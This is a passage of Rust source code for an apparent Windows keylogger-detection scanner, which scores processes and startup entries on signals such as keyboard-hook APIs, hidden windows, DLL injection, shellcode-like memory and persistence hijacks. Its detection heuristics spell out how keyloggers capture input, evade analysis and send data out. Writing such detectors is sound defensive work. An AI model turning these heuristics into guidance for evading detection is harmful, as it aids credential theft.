use crate::actions::compute_sha256_file;
use crate::detector::pe_analyzer::{
    analyze_binary_file, analyze_cmdline_and_scripts, analyze_pe_imports_quick,
};
use crate::models::{
    AllowlistConfig, Evidence, FileScanItem, FileScanProgress, LoadedModuleInfo,
    NetworkConnection, PeAnalysisSummary, PersistenceEntry, PersistenceKind, ProcessFinding,
    RiskLevel, ScanProgress, ScanReport, SignatureStatus,
};
use crate::win32::devices::enumerate_keyboard_devices;
use crate::win32::drivers::audit_kernel_drivers;
use crate::win32::network::get_connections_by_pid;
use crate::win32::persistence::{collect_persistence_items, RawPersistenceItem};
use crate::win32::process::{
    enumerate_processes, get_visible_window_pids, inspect_clipboard, RawProcessInfo,
};
use crate::win32::signature::verify_file_signature;
use crate::win32::{
    current_timestamp, is_process_elevated, is_user_writable_location, is_windows_system_dir,
};
use std::collections::{HashMap, HashSet};
use std::path::Path;
use std::time::Instant;

const CORE_WINDOWS_PROCS: &[(&str, &str)] = &[
    ("svchost.exe", "c:\\windows\\system32\\svchost.exe"),
    ("lsass.exe", "c:\\windows\\system32\\lsass.exe"),
    ("csrss.exe", "c:\\windows\\system32\\csrss.exe"),
    ("wininit.exe", "c:\\windows\\system32\\wininit.exe"),
    ("winlogon.exe", "c:\\windows\\system32\\winlogon.exe"),
    ("services.exe", "c:\\windows\\system32\\services.exe"),
    ("smss.exe", "c:\\windows\\system32\\smss.exe"),
    ("dwm.exe", "c:\\windows\\system32\\dwm.exe"),
    ("taskhostw.exe", "c:\\windows\\system32\\taskhostw.exe"),
    ("ctfmon.exe", "c:\\windows\\system32\\ctfmon.exe"),
    ("conhost.exe", "c:\\windows\\system32\\conhost.exe"),
    ("spoolsv.exe", "c:\\windows\\system32\\spoolsv.exe"),
    ("explorer.exe", "c:\\windows\\explorer.exe"),
    ("runtimebroker.exe", "c:\\windows\\system32\\runtimebroker.exe"),
    ("sihost.exe", "c:\\windows\\system32\\sihost.exe"),
];

const KNOWN_JIT_PROCESSES: &[&str] = &[
    "chrome.exe",
    "msedge.exe",
    "msedgewebview2.exe",
    "firefox.exe",
    "brave.exe",
    "opera.exe",
    "vivaldi.exe",
    "code.exe",
    "cursor.exe",
    "windsurf.exe",
    "antigravity.exe",
    "electron.exe",
    "node.exe",
    "deno.exe",
    "bun.exe",
    "java.exe",
    "javaw.exe",
    "dotnet.exe",
    "discord.exe",
    "slack.exe",
    "teams.exe",
    "ms-teams.exe",
    "spotify.exe",
    "steamwebhelper.exe",
    "powershell.exe",
    "pwsh.exe",
    "devenv.exe",
    "rider64.exe",
    "idea64.exe",
    "obsidian.exe",
    "notion.exe",
    "figma.exe",
    "whatsapp.exe",
    "telegram.exe",
    "epicgameslauncher.exe",
    "epicwebhelper.exe",
    "steam.exe",
    "battle.net.exe",
    "nvidia overlay.exe",
    "nvidia share.exe",
    "overlay.exe",
    "obs64.exe",
    "zen.exe",
    "arc.exe",
    "opera_gx.exe",
    "vlc.exe",
    "mpv.exe",
    "zoom.exe",
    "blender.exe",
    "unity.exe",
    "godot.exe",
];

pub fn run_full_scan<F>(
    deep_mode: bool,
    allowlist: &AllowlistConfig,
    mut on_progress: F,
) -> ScanReport
where
    F: FnMut(ScanProgress),
{
    let started = Instant::now();
    let self_pid = std::process::id();

    on_progress(ScanProgress {
        stage: "Mapping active network connections and windows...".to_string(),
        fraction: 0.08,
    });
    let net_by_pid = get_connections_by_pid();
    let visible_pids = get_visible_window_pids();

    on_progress(ScanProgress {
        stage: "Auditing persistence & autorun locations...".to_string(),
        fraction: 0.16,
    });
    let raw_persistence = collect_persistence_items();
    let persisted_paths: HashSet<String> = raw_persistence
        .iter()
        .filter(|p| !p.target_path.is_empty())
        .map(|p| p.target_path.to_ascii_lowercase())
        .collect();

    on_progress(ScanProgress {
        stage: "Enumerating running processes, modules, and memory...".to_string(),
        fraction: 0.28,
    });
    let raw_processes = enumerate_processes(deep_mode);

    let pid_lookup: HashMap<u32, (String, String)> = raw_processes
        .iter()
        .map(|p| (p.pid, (p.name.clone(), p.path.clone())))
        .collect();
    let clipboard = inspect_clipboard(&pid_lookup);

    let total_procs = raw_processes.len();
    let mut total_modules_scanned = 0usize;
    let mut process_findings = Vec::with_capacity(total_procs);

    for (idx, raw) in raw_processes.iter().enumerate() {
        if raw.pid == self_pid {
            continue;
        }
        if idx % 10 == 0 {
            let frac = 0.30 + 0.45 * (idx as f32 / total_procs.max(1) as f32);
            on_progress(ScanProgress {
                stage: format!("Analyzing processes ({}/{}) — {}", idx + 1, total_procs, raw.name),
                fraction: frac,
            });
        }

        total_modules_scanned += raw.modules.len();
        let finding = evaluate_process(
            raw,
            visible_pids.contains(&raw.pid),
            net_by_pid.get(&raw.pid).cloned().unwrap_or_default(),
            clipboard.owner_pid == Some(raw.pid) || clipboard.open_window_pid == Some(raw.pid),
            &persisted_paths,
            allowlist,
        );
        process_findings.push(finding);
    }

    process_findings.sort_by(|a, b| {
        a.is_trusted_by_user
            .cmp(&b.is_trusted_by_user)
            .then_with(|| b.risk_score.cmp(&a.risk_score))
            .then_with(|| a.name.to_ascii_lowercase().cmp(&b.name.to_ascii_lowercase()))
    });

    on_progress(ScanProgress {
        stage: "Scoring persistence targets (Run, Tasks, Services, AppInit)...".to_string(),
        fraction: 0.80,
    });
    let total_persistence_scanned = raw_persistence.len();
    let mut persistence_entries: Vec<PersistenceEntry> = raw_persistence
        .into_iter()
        .map(|item| evaluate_persistence_item(item, allowlist))
        .collect();
    persistence_entries.sort_by(|a, b| b.risk_score.cmp(&a.risk_score).then_with(|| a.name.cmp(&b.name)));

    on_progress(ScanProgress {
        stage: "Auditing kernel keyboard/HID filter drivers & input devices...".to_string(),
        fraction: 0.92,
    });
    let (drivers, total_drivers_scanned) = audit_kernel_drivers();
    let input_devices = enumerate_keyboard_devices();

    on_progress(ScanProgress {
        stage: "Finalizing scan report...".to_string(),
        fraction: 1.0,
    });

    ScanReport {
        timestamp: current_timestamp(),
        duration_ms: started.elapsed().as_millis() as u64,
        is_admin: is_process_elevated(),
        processes: process_findings,
        drivers,
        persistence: persistence_entries,
        input_devices,
        clipboard,
        hook_probe: None,
        total_processes_scanned: total_procs,
        total_modules_scanned,
        total_drivers_scanned,
        total_persistence_scanned,
    }
}

pub fn evaluate_process(
    raw: &RawProcessInfo,
    has_visible_window: bool,
    connections: Vec<NetworkConnection>,
    is_clipboard_owner: bool,
    persisted_paths: &HashSet<String>,
    allowlist: &AllowlistConfig,
) -> ProcessFinding {
    let mut evidence = Vec::new();
    let mut score: i32 = 0;

    let signature = if raw.path.is_empty() {
        SignatureStatus::Unknown
    } else {
        verify_file_signature(&raw.path)
    };

    let is_ms_signed = signature.is_microsoft();
    let is_ms_system = is_ms_signed && is_windows_system_dir(&raw.path);
    let scan_strings = !is_ms_signed;
    let file_analysis = analyze_binary_file(&raw.path, scan_strings);
    let mut pe_summary = file_analysis.pe_summary;
    let blake3_hash = file_analysis.blake3_hash;

    // Inspect interpreter command lines & target scripts (Python, PowerShell, VBS, AHK, Node, MSHTA)
    analyze_cmdline_and_scripts(&raw.name, &raw.command_line, &mut pe_summary);

    let is_trusted_by_user = allowlist.is_trusted(&raw.path, &blake3_hash);

    // --- 1. Process Masquerading Check ---
    let mut is_masquerading = false;
    let name_lower = raw.name.to_ascii_lowercase();
    let path_lower = raw.path.to_ascii_lowercase();
    if !path_lower.is_empty() {
        for &(sys_name, canonical_path) in CORE_WINDOWS_PROCS {
            if name_lower == sys_name {
                let in_syswow = canonical_path.replace("\\system32\\", "\\syswow64\\");
                let in_winsxs = path_lower.starts_with("c:\\windows\\winsxs\\");
                if path_lower != canonical_path && path_lower != in_syswow && !in_winsxs {
                    is_masquerading = true;
                    score += 65;
                    evidence.push(Evidence {
                        category: "Evasion".to_string(),
                        tag: "Process Masquerading".to_string(),
                        weight: 65,
                        detail: format!(
                            "'{}' is running from '{}' instead of '{}'",
                            raw.name, raw.path, canonical_path
                        ),
                    });
                } else if !signature.is_microsoft() && signature != SignatureStatus::Unknown {
                    score += 60;
                    evidence.push(Evidence {
                        category: "Signature".to_string(),
                        tag: "Spoofed System Binary".to_string(),
                        weight: 60,
                        detail: format!("System process '{}' lacks a valid Microsoft signature", raw.name),
                    });
                }
            }
        }
    }

    // --- 2. Signature Integrity ---
    if let SignatureStatus::InvalidOrTampered { ref reason } = signature {
        score += 70;
        evidence.push(Evidence {
            category: "Signature".to_string(),
            tag: "Tampered Signature".to_string(),
            weight: 70,
            detail: reason.clone(),
        });
    }

    // --- 3. Script-Based Keylogger & Exfiltration Detection (catches signed interpreters running malicious scripts!) ---
    if !pe_summary.script_matches.is_empty() {
        let match_count = pe_summary.script_matches.len();
        let w = if match_count >= 2 { 65 } else { 52 };
        score += w;
        evidence.push(Evidence {
            category: "Script Keylogger".to_string(),
            tag: "Malicious Script Input Capture".to_string(),
            weight: w,
            detail: format!(
                "Script {} matched keylogging patterns: {}",
                pe_summary.scanned_script_path.as_deref().unwrap_or("(inline)"),
                pe_summary.script_matches.join(", ")
            ),
        });
    }

    if !pe_summary.exfil_indicators.is_empty() {
        let has_script_or_native =
            !pe_summary.script_matches.is_empty() || pe_summary.has_any_keylog_capability();
        let w = if has_script_or_native { 38 } else { 15 };
        score += w;
        evidence.push(Evidence {
            category: "Exfiltration".to_string(),
            tag: "Exfil Endpoint Found".to_string(),
            weight: w,
            detail: format!(
                "Embedded exfiltration indicators: {}",
                pe_summary.exfil_indicators.join(", ")
            ),
        });
    }

    // --- 4. Native PE/IAT Keylogging Capabilities ---
    let mut has_native_keylog_signal = !pe_summary.script_matches.is_empty();
    let is_unsigned_or_untrusted = !signature.is_valid();

    if !is_ms_signed {
        // Low-level & global keyboard hook APIs
        let has_set_hook = pe_summary
            .hook_apis
            .iter()
            .any(|a| a.starts_with("SetWindowsHookEx"));
        if has_set_hook {
            has_native_keylog_signal = true;
            let w = if is_unsigned_or_untrusted { 36 } else { 8 };
            score += w;
            evidence.push(Evidence {
                category: "Keyboard Hook".to_string(),
                tag: "SetWindowsHookEx".to_string(),
                weight: w,
                detail: format!("Imports global hook APIs: {}", pe_summary.hook_apis.join(", ")),
            });
        }

        // Keystate polling APIs
        let has_async_key = pe_summary
            .polling_apis
            .iter()
            .any(|a| a == "GetAsyncKeyState" || a == "GetKeyboardState");
        let has_key_translate = pe_summary
            .polling_apis
            .iter()
            .any(|a| a.starts_with("ToUnicode") || a.starts_with("ToAscii") || a.starts_with("MapVirtualKey"));

        if has_async_key {
            has_native_keylog_signal = true;
            let w = if is_unsigned_or_untrusted {
                if has_key_translate { 32 } else { 22 }
            } else {
                4
            };
            score += w;
            evidence.push(Evidence {
                category: "Keystate Polling".to_string(),
                tag: "GetAsyncKeyState".to_string(),
                weight: w,
                detail: format!("Imports key-polling APIs: {}", pe_summary.polling_apis.join(", ")),
            });
        }

        // Raw Input / HID / DirectInput APIs
        let has_raw_input = pe_summary.raw_input_apis.iter().any(|a| {
            a == "RegisterRawInputDevices"
                || a == "GetRawInputData"
                || a == "GetRawInputBuffer"
                || a == "HidD_GetInputReport"
        });
        if has_raw_input {
            has_native_keylog_signal = true;
            let w = if is_unsigned_or_untrusted {
                if pe_summary.has_input_sink_pattern { 42 } else { 28 }
            } else {
                5
            };
            score += w;
            evidence.push(Evidence {
                category: "Raw Input".to_string(),
                tag: if pe_summary.has_input_sink_pattern {
                    "Raw Input (INPUTSINK)"
                } else {
                    "Raw Input API"
                }
                .to_string(),
                weight: w,
                detail: format!("Imports raw HID/keyboard APIs: {}", pe_summary.raw_input_apis.join(", ")),
            });
        }

        // Dynamic API resolution + embedded keylogger strings (evades static IAT!)
        if !pe_summary.matched_signatures.is_empty() {
            has_native_keylog_signal = true;
            let dynamic_evasion = !pe_summary.dynamic_resolve_apis.is_empty()
                && pe_summary.hook_apis.is_empty()
                && pe_summary.polling_apis.is_empty();
            let base_w = if is_unsigned_or_untrusted {
                if dynamic_evasion { 42 } else { 30 }
            } else {
                // Even signed apps shouldn't contain explicit keylogger/pynput strings
                if pe_summary.matched_signatures.iter().any(|s| {
                    s.contains("Keyword:") || s.contains("Python:") || s.contains("Log format:")
                }) {
                    35
                } else {
                    8
                }
            };
            let bonus = ((pe_summary.matched_signatures.len().saturating_sub(1)) as i32 * 6).min(18);
            let w = base_w + bonus;
            score += w;
            evidence.push(Evidence {
                category: if dynamic_evasion { "Evasion / Dynamic API" } else { "Binary Signatures" }.to_string(),
                tag: format!("{} Keylog Pattern(s)", pe_summary.matched_signatures.len()),
                weight: w,
                detail: pe_summary.matched_signatures.join(", "),
            });
        }

        // Clipboard sniffing + keylogging combination
        if !pe_summary.clipboard_apis.is_empty() && has_native_keylog_signal && is_unsigned_or_untrusted {
            score += 12;
            evidence.push(Evidence {
                category: "Clipboard".to_string(),
                tag: "Clipboard Capture".to_string(),
                weight: 12,
                detail: format!("Imports clipboard monitoring APIs: {}", pe_summary.clipboard_apis.join(", ")),
            });
        }

        // Foreground window title tracking + keylogging
        if pe_summary.window_tracking_apis.len() >= 2 && has_native_keylog_signal && is_unsigned_or_untrusted {
            score += 10;
            evidence.push(Evidence {
                category: "Context Capture".to_string(),
                tag: "Window Title Tracking".to_string(),
                weight: 10,
                detail: "Tracks active window titles alongside keyboard capture (typical of credential keyloggers)".to_string(),
            });
        }

        // Screen capture + keylogging
        if pe_summary.screen_capture_apis.len() >= 2 && has_native_keylog_signal && is_unsigned_or_untrusted {
            score += 8;
            evidence.push(Evidence {
                category: "Spyware".to_string(),
                tag: "Screen Capture".to_string(),
                weight: 8,
                detail: "Imports screen-capture APIs (BitBlt/CreateCompatibleBitmap) alongside keylogging APIs".to_string(),
            });
        }

        // Packer / High Entropy + Unsigned
        if is_unsigned_or_untrusted && (!pe_summary.packer_names.is_empty() || pe_summary.max_section_entropy > 7.25) {
            let w = if has_native_keylog_signal || !pe_summary.dynamic_resolve_apis.is_empty() {
                18
            } else {
                8
            };
            score += w;
            evidence.push(Evidence {
                category: "Obfuscation".to_string(),
                tag: if !pe_summary.packer_names.is_empty() {
                    format!("Packed ({})", pe_summary.packer_names.join(","))
                } else {
                    format!("High Entropy ({:.2})", pe_summary.max_section_entropy)
                },
                weight: w,
                detail: format!(
                    "Unsigned binary has max section entropy {:.2} (packers: {}) — common in obfuscated keyloggers",
                    pe_summary.max_section_entropy,
                    if pe_summary.packer_names.is_empty() {
                        "none named".to_string()
                    } else {
                        pe_summary.packer_names.join(", ")
                    }
                ),
            });
        }
    }

    // --- 5. Behavioral & Environmental Multipliers (only amplify when keylogging capability exists!) ---
    if has_native_keylog_signal {
        if !has_visible_window && (is_unsigned_or_untrusted || !pe_summary.script_matches.is_empty()) {
            score += 18;
            evidence.push(Evidence {
                category: "Stealth".to_string(),
                tag: "Hidden / Windowless".to_string(),
                weight: 18,
                detail: "Runs silently without any visible desktop window while capable of keyboard capture".to_string(),
            });
        }

        if is_user_writable_location(&raw.path) && is_unsigned_or_untrusted {
            score += 15;
            evidence.push(Evidence {
                category: "Location".to_string(),
                tag: "User-Writable Path".to_string(),
                weight: 15,
                detail: format!("Unsigned binary executing from user-writable location: {}", raw.path),
            });
        }

        if persisted_paths.contains(&path_lower) && is_unsigned_or_untrusted {
            score += 15;
            evidence.push(Evidence {
                category: "Persistence".to_string(),
                tag: "Auto-Start Persistent".to_string(),
                weight: 15,
                detail: "Configured to survive reboots via Windows startup/persistence".to_string(),
            });
        }
    }

    // --- 6. Network Exfiltration Correlation ---
    let external_conns: Vec<&NetworkConnection> = connections.iter().filter(|c| c.is_external).collect();
    let suspicious_port_conns: Vec<&NetworkConnection> = external_conns
        .iter()
        .copied()
        .filter(|c| c.suspicious_port_label.is_some())
        .collect();

    if !suspicious_port_conns.is_empty() && (has_native_keylog_signal || is_unsigned_or_untrusted) {
        let w = if has_native_keylog_signal { 30 } else { 15 };
        score += w;
        let desc: Vec<String> = suspicious_port_conns
            .iter()
            .take(3)
            .map(|c| format!("{} ({})", c.remote_addr, c.suspicious_port_label.as_deref().unwrap_or("")))
            .collect();
        evidence.push(Evidence {
            category: "Network".to_string(),
            tag: "Suspicious Exfil Port".to_string(),
            weight: w,
            detail: format!("Active outbound connection to high-risk port: {}", desc.join(", ")),
        });
    } else if !external_conns.is_empty() && has_native_keylog_signal && (is_unsigned_or_untrusted || !pe_summary.script_matches.is_empty()) {
        score += 14;
        evidence.push(Evidence {
            category: "Network".to_string(),
            tag: format!("{} Outbound Conn(s)", external_conns.len()),
            weight: 14,
            detail: format!(
                "Keylogging-capable process has active outbound connection(s) (e.g. {})",
                external_conns[0].remote_addr
            ),
        });
    }

    // --- 7. Loaded DLL Inspection (Catches Global SetWindowsHookEx DLL Injection!) ---
    let exe_dir = Path::new(&raw.path)
        .parent()
        .map(|p| p.to_string_lossy().to_ascii_lowercase())
        .unwrap_or_default();
    let mut suspicious_modules = Vec::new();
    let mut injected_keylog_dll_found = false;
    let mut injected_unsigned_dll_in_ms = false;

    for (mod_name, mod_path) in &raw.modules {
        let mod_lower = mod_path.to_ascii_lowercase();
        if mod_lower == path_lower || mod_lower.is_empty() {
            continue;
        }
        if is_windows_system_dir(mod_path) {
            continue;
        }
        if allowlist.is_trusted(mod_path, "") {
            continue;
        }
        // Check if DLL is outside the process's own application directory (classic global hook / DLL injection pattern!)
        let same_dir = is_same_app_bundle(&exe_dir, &mod_lower);
        let in_user_writable = is_user_writable_location(mod_path);

        if !same_dir || in_user_writable {
            let mod_sig = verify_file_signature(mod_path);
            if !mod_sig.is_valid() {
                let mod_apis = analyze_pe_imports_quick(mod_path);
                let has_hook_or_key = !mod_apis.is_empty();

                if has_hook_or_key && !same_dir {
                    injected_keylog_dll_found = true;
                    suspicious_modules.push(LoadedModuleInfo {
                        name: mod_name.clone(),
                        path: mod_path.clone(),
                        signature: mod_sig,
                        keylog_apis: mod_apis,
                        suspicious_reason: Some(
                            "Unsigned foreign DLL with keyboard-hooking APIs loaded into this process (global hook / DLL injection)".to_string(),
                        ),
                    });
                } else if is_ms_system && in_user_writable {
                    injected_unsigned_dll_in_ms = true;
                    suspicious_modules.push(LoadedModuleInfo {
                        name: mod_name.clone(),
                        path: mod_path.clone(),
                        signature: mod_sig,
                        keylog_apis: mod_apis,
                        suspicious_reason: Some(
                            "Unsigned DLL from user-writable folder injected into a Microsoft system process".to_string(),
                        ),
                    });
                } else if matches!(mod_sig, SignatureStatus::InvalidOrTampered { .. }) {
                    suspicious_modules.push(LoadedModuleInfo {
                        name: mod_name.clone(),
                        path: mod_path.clone(),
                        signature: mod_sig,
                        keylog_apis: mod_apis,
                        suspicious_reason: Some("Loaded DLL has an invalid or tampered digital signature".to_string()),
                    });
                }
            }
        }
    }

    if injected_keylog_dll_found {
        score += 65;
        evidence.push(Evidence {
            category: "DLL Injection".to_string(),
            tag: "Injected Keylog DLL".to_string(),
            weight: 65,
            detail: format!(
                "Unsigned foreign DLL(s) with keylogging APIs loaded inside {}: {}",
                raw.name,
                suspicious_modules
                    .iter()
                    .map(|m| m.name.as_str())
                    .collect::<Vec<_>>()
                    .join(", ")
            ),
        });
    } else if injected_unsigned_dll_in_ms {
        score += 52;
        evidence.push(Evidence {
            category: "DLL Injection".to_string(),
            tag: "Foreign DLL in System Proc".to_string(),
            weight: 52,
            detail: format!(
                "Unsigned DLL from user-writable directory injected into Microsoft process {}",
                raw.name
            ),
        });
    }

    // --- 8. Unbacked Private Executable Memory (Shellcode / Process Hollowing) ---
    let is_known_jit = KNOWN_JIT_PROCESSES
        .iter()
        .any(|j| j.eq_ignore_ascii_case(&name_lower));
    if raw.unbacked_rwx_regions > 0 && !is_known_jit {
        let w = if is_ms_system || has_native_keylog_signal {
            38
        } else if is_unsigned_or_untrusted {
            24
        } else {
            10
        };
        score += w;
        evidence.push(Evidence {
            category: "Memory Injection".to_string(),
            tag: format!("{} Unbacked RWX Region(s)", raw.unbacked_rwx_regions),
            weight: w,
            detail: format!(
                "Detected {} private executable memory region(s) not backed by a file on disk (possible shellcode or reflective DLL injection)",
                raw.unbacked_rwx_regions
            ),
        });
    }

    // --- 9. Active Clipboard Lock ---
    if is_clipboard_owner && has_native_keylog_signal && is_unsigned_or_untrusted {
        score += 12;
        evidence.push(Evidence {
            category: "Clipboard".to_string(),
            tag: "Active Clipboard Owner".to_string(),
            weight: 12,
            detail: "Unsigned keylogging-capable process is currently interacting with the Windows clipboard".to_string(),
        });
    }

    // --- Legitimate Signed App & Interactive Desktop GUI Calibration (Prevent False Positives) ---
    // 1. Validly signed Microsoft or third-party utilities (e.g. PowerToys, Logitech, NVIDIA, Steam, browsers)
    //    commonly use keyboard hooks for hotkeys/overlays even when running in the tray without a main window.
    //    Never alarm on them unless there is an actual hard threat indicator (injection, script keylogger,
    //    exfiltration endpoint, explicit keylogger framework string, or tampered signature).
    // 2. Unsigned interactive desktop GUI apps / indie games / local dev builds (winit, SDL2, GLFW, Qt, Unity)
    //    that have a visible window legitimately import GetAsyncKeyState / GetKeyboardState / ToUnicode /
    //    RegisterRawInputDevices (WITHOUT RIDEV_INPUTSINK). If there is NO global hook, NO RIDEV_INPUTSINK,
    //    NO script/exfil/injection/persistence/masquerading, cap to Low (informational) so local apps never false-positive!
    let has_explicit_keylogger_sig = pe_summary.matched_signatures.iter().any(|s| {
        s.contains("Keyword:") || s.contains("Python:") || s.contains("Log format:")
    });
    let has_global_set_hook = pe_summary
        .hook_apis
        .iter()
        .any(|a| a.starts_with("SetWindowsHookEx"));
    let has_hard_threat_indicator = is_masquerading
        || !pe_summary.script_matches.is_empty()
        || !pe_summary.exfil_indicators.is_empty()
        || has_explicit_keylogger_sig
        || injected_keylog_dll_found
        || injected_unsigned_dll_in_ms
        || matches!(signature, SignatureStatus::InvalidOrTampered { .. });

    if is_ms_signed && !has_hard_threat_indicator && raw.unbacked_rwx_regions == 0 {
        score = 0;
        evidence.clear();
    } else if signature.is_valid() && !has_hard_threat_indicator && score > 18 {
        score = 18;
    } else if has_visible_window
        && !has_hard_threat_indicator
        && !has_global_set_hook
        && !pe_summary.has_input_sink_pattern
        && !persisted_paths.contains(&path_lower)
        && suspicious_port_conns.is_empty()
        && raw.unbacked_rwx_regions == 0
        && score > 24
    {
        score = 24;
    }

    let final_score = if is_trusted_by_user {
        0
    } else {
        score.clamp(0, 100) as u32
    };
    let risk_level = if is_trusted_by_user {
        RiskLevel::Safe
    } else {
        RiskLevel::from_score(final_score)
    };

    let summary = build_process_summary(raw, &signature, risk_level, &evidence, is_trusted_by_user);

    ProcessFinding {
        pid: raw.pid,
        parent_pid: raw.parent_pid,
        name: raw.name.clone(),
        path: raw.path.clone(),
        command_line: raw.command_line.clone(),
        blake3_hash,
        signature,
        has_visible_window,
        is_elevated_or_protected: raw.is_elevated_or_protected,
        risk_score: final_score,
        risk_level,
        summary,
        evidence,
        pe_summary,
        suspicious_modules,
        total_modules: raw.modules.len(),
        unbacked_rwx_regions: raw.unbacked_rwx_regions,
        connections,
        is_clipboard_owner,
        is_trusted_by_user,
    }
}

fn evaluate_persistence_item(
    item: RawPersistenceItem,
    allowlist: &AllowlistConfig,
) -> PersistenceEntry {
    let mut evidence = Vec::new();
    let mut score: i32 = 0;

    let sig = if item.target_path.is_empty() {
        SignatureStatus::Unknown
    } else {
        verify_file_signature(&item.target_path)
    };

    let is_ms = sig.is_microsoft();
    let file_res = analyze_binary_file(&item.target_path, !is_ms);
    let mut pe = file_res.pe_summary;
    let exe_name = Path::new(&item.target_path)
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    analyze_cmdline_and_scripts(&exe_name, &item.raw_value, &mut pe);

    let is_windows_apps_alias = item
        .target_path
        .to_ascii_lowercase()
        .contains("\\appdata\\local\\microsoft\\windowsapps\\");
    if is_windows_apps_alias && matches!(sig, SignatureStatus::Unsigned | SignatureStatus::Unknown) {
        return PersistenceEntry {
            id: item.id,
            location: item.location,
            source_kind: item.kind,
            name: item.name,
            raw_value: item.raw_value,
            target_path: item.target_path,
            signature: SignatureStatus::MicrosoftSigned {
                publisher: "Windows Store App Alias".to_string(),
            },
            risk_score: 0,
            risk_level: RiskLevel::Safe,
            evidence: Vec::new(),
            summary: "Windows Store (MSIX) app execution alias.".to_string(),
            is_trusted_by_user: false,
        };
    }

    if allowlist.is_trusted(&item.target_path, &file_res.blake3_hash) {
        return PersistenceEntry {
            id: item.id,
            location: item.location,
            source_kind: item.kind,
            name: item.name,
            raw_value: item.raw_value,
            target_path: item.target_path,
            signature: sig,
            risk_score: 0,
            risk_level: RiskLevel::Safe,
            evidence: Vec::new(),
            summary: "Trusted by user allowlist.".to_string(),
            is_trusted_by_user: true,
        };
    }

    // High-risk persistence mechanisms themselves
    match &item.kind {
        PersistenceKind::AppInitDlls => {
            let w = if sig.is_valid() { 45 } else { 85 };
            score += w;
            evidence.push(Evidence {
                category: "Global Injection".to_string(),
                tag: "AppInit_DLLs".to_string(),
                weight: w,
                detail: item.extra_note.clone().unwrap_or_default(),
            });
        }
        PersistenceKind::Winlogon { .. } => {
            score += 80;
            evidence.push(Evidence {
                category: "System Hijack".to_string(),
                tag: "Winlogon Hijack".to_string(),
                weight: 80,
                detail: item.extra_note.clone().unwrap_or_default(),
            });
        }
        PersistenceKind::ImageFileExecutionOptions { .. } => {
            score += 75;
            evidence.push(Evidence {
                category: "System Hijack".to_string(),
                tag: "IFEO Debugger".to_string(),
                weight: 75,
                detail: item.extra_note.clone().unwrap_or_default(),
            });
        }
        _ => {}
    }

    if let SignatureStatus::InvalidOrTampered { ref reason } = sig {
        score += 70;
        evidence.push(Evidence {
            category: "Signature".to_string(),
            tag: "Tampered Signature".to_string(),
            weight: 70,
            detail: reason.clone(),
        });
    }

    if !pe.script_matches.is_empty() {
        score += 70;
        evidence.push(Evidence {
            category: "Script Keylogger".to_string(),
            tag: "Startup Keylogger Script".to_string(),
            weight: 70,
            detail: format!("Startup script matched: {}", pe.script_matches.join(", ")),
        });
    }

    if !sig.is_valid() {
        if pe.hook_apis.iter().any(|a| a.starts_with("SetWindowsHookEx")) {
            score += 45;
            evidence.push(Evidence {
                category: "Keyboard Hook".to_string(),
                tag: "SetWindowsHookEx".to_string(),
                weight: 45,
                detail: "Unsigned startup binary imports global keyboard hook APIs".to_string(),
            });
        }
        if pe.polling_apis.iter().any(|a| a == "GetAsyncKeyState" || a == "GetKeyboardState") {
            score += 35;
            evidence.push(Evidence {
                category: "Keystate Polling".to_string(),
                tag: "GetAsyncKeyState".to_string(),
                weight: 35,
                detail: "Unsigned startup binary imports keystate polling APIs".to_string(),
            });
        }
        if !pe.raw_input_apis.is_empty() {
            score += 35;
            evidence.push(Evidence {
                category: "Raw Input".to_string(),
                tag: "Raw Input API".to_string(),
                weight: 35,
                detail: "Unsigned startup binary imports Raw Input APIs".to_string(),
            });
        }
        if !pe.matched_signatures.is_empty() {
            score += 40;
            evidence.push(Evidence {
                category: "Signatures".to_string(),
                tag: "Keylog Strings".to_string(),
                weight: 40,
                detail: pe.matched_signatures.join(", "),
            });
        }
        if !pe.exfil_indicators.is_empty() {
            score += 35;
            evidence.push(Evidence {
                category: "Exfiltration".to_string(),
                tag: "Exfil Endpoint".to_string(),
                weight: 35,
                detail: pe.exfil_indicators.join(", "),
            });
        }
        if is_user_writable_location(&item.target_path) {
            let w = if pe.has_any_keylog_capability() { 18 } else { 10 };
            score += w;
            evidence.push(Evidence {
                category: "Location".to_string(),
                tag: "User-Writable Startup".to_string(),
                weight: w,
                detail: format!("Unsigned auto-start target in user-writable folder: {}", item.target_path),
            });
        }
    }

    let final_score = score.clamp(0, 100) as u32;
    let risk_level = RiskLevel::from_score(final_score);
    let summary = if evidence.is_empty() {
        format!("Verified startup entry ({}).", sig.short_label())
    } else {
        evidence
            .iter()
            .take(2)
            .map(|e| e.detail.as_str())
            .collect::<Vec<_>>()
            .join(" • ")
    };

    PersistenceEntry {
        id: item.id,
        location: item.location,
        source_kind: item.kind,
        name: item.name,
        raw_value: item.raw_value,
        target_path: item.target_path,
        signature: sig,
        risk_score: final_score,
        risk_level,
        evidence,
        summary,
        is_trusted_by_user: false,
    }
}

fn build_process_summary(
    raw: &RawProcessInfo,
    sig: &SignatureStatus,
    risk: RiskLevel,
    evidence: &[Evidence],
    is_trusted: bool,
) -> String {
    if is_trusted {
        return "Marked as trusted in your allowlist.".to_string();
    }
    if evidence.is_empty() {
        return format!("No keylogging behavior detected ({}).", sig.short_label());
    }
    let tags: Vec<&str> = evidence.iter().take(3).map(|e| e.tag.as_str()).collect();
    match risk {
        RiskLevel::Critical => format!(
            "Strong keylogger indicators in {}: {}",
            raw.name,
            tags.join(", ")
        ),
        RiskLevel::High => format!(
            "High-risk keyboard capture indicators: {}",
            tags.join(", ")
        ),
        RiskLevel::Medium => format!("Suspicious indicators worth reviewing: {}", tags.join(", ")),
        RiskLevel::Low => format!("Minor input/system indicators ({})", tags.join(", ")),
        RiskLevel::Safe => format!("Clean ({})", sig.short_label()),
    }
}

/// Checks whether `mod_lower` resides inside the same application directory tree as `exe_dir`
/// (including sibling folders like `App\bin\app.exe` loading `App\lib\foo.dll`), while rejecting
/// shared generic folders like `Temp`, `Downloads`, `Desktop`, or `AppData\Local`.
fn is_same_app_bundle(exe_dir: &str, mod_lower: &str) -> bool {
    if exe_dir.is_empty() {
        return false;
    }
    if mod_lower.starts_with(exe_dir) {
        return true;
    }
    if let Some(parent) = Path::new(exe_dir).parent() {
        let p_str = parent.to_string_lossy().to_ascii_lowercase();
        let is_generic_root = p_str.len() <= 3
            || p_str.ends_with("\\temp")
            || p_str.ends_with("\\tmp")
            || p_str.ends_with("\\downloads")
            || p_str.ends_with("\\desktop")
            || p_str.ends_with("\\documents")
            || p_str.ends_with("\\appdata\\local")
            || p_str.ends_with("\\appdata\\roaming")
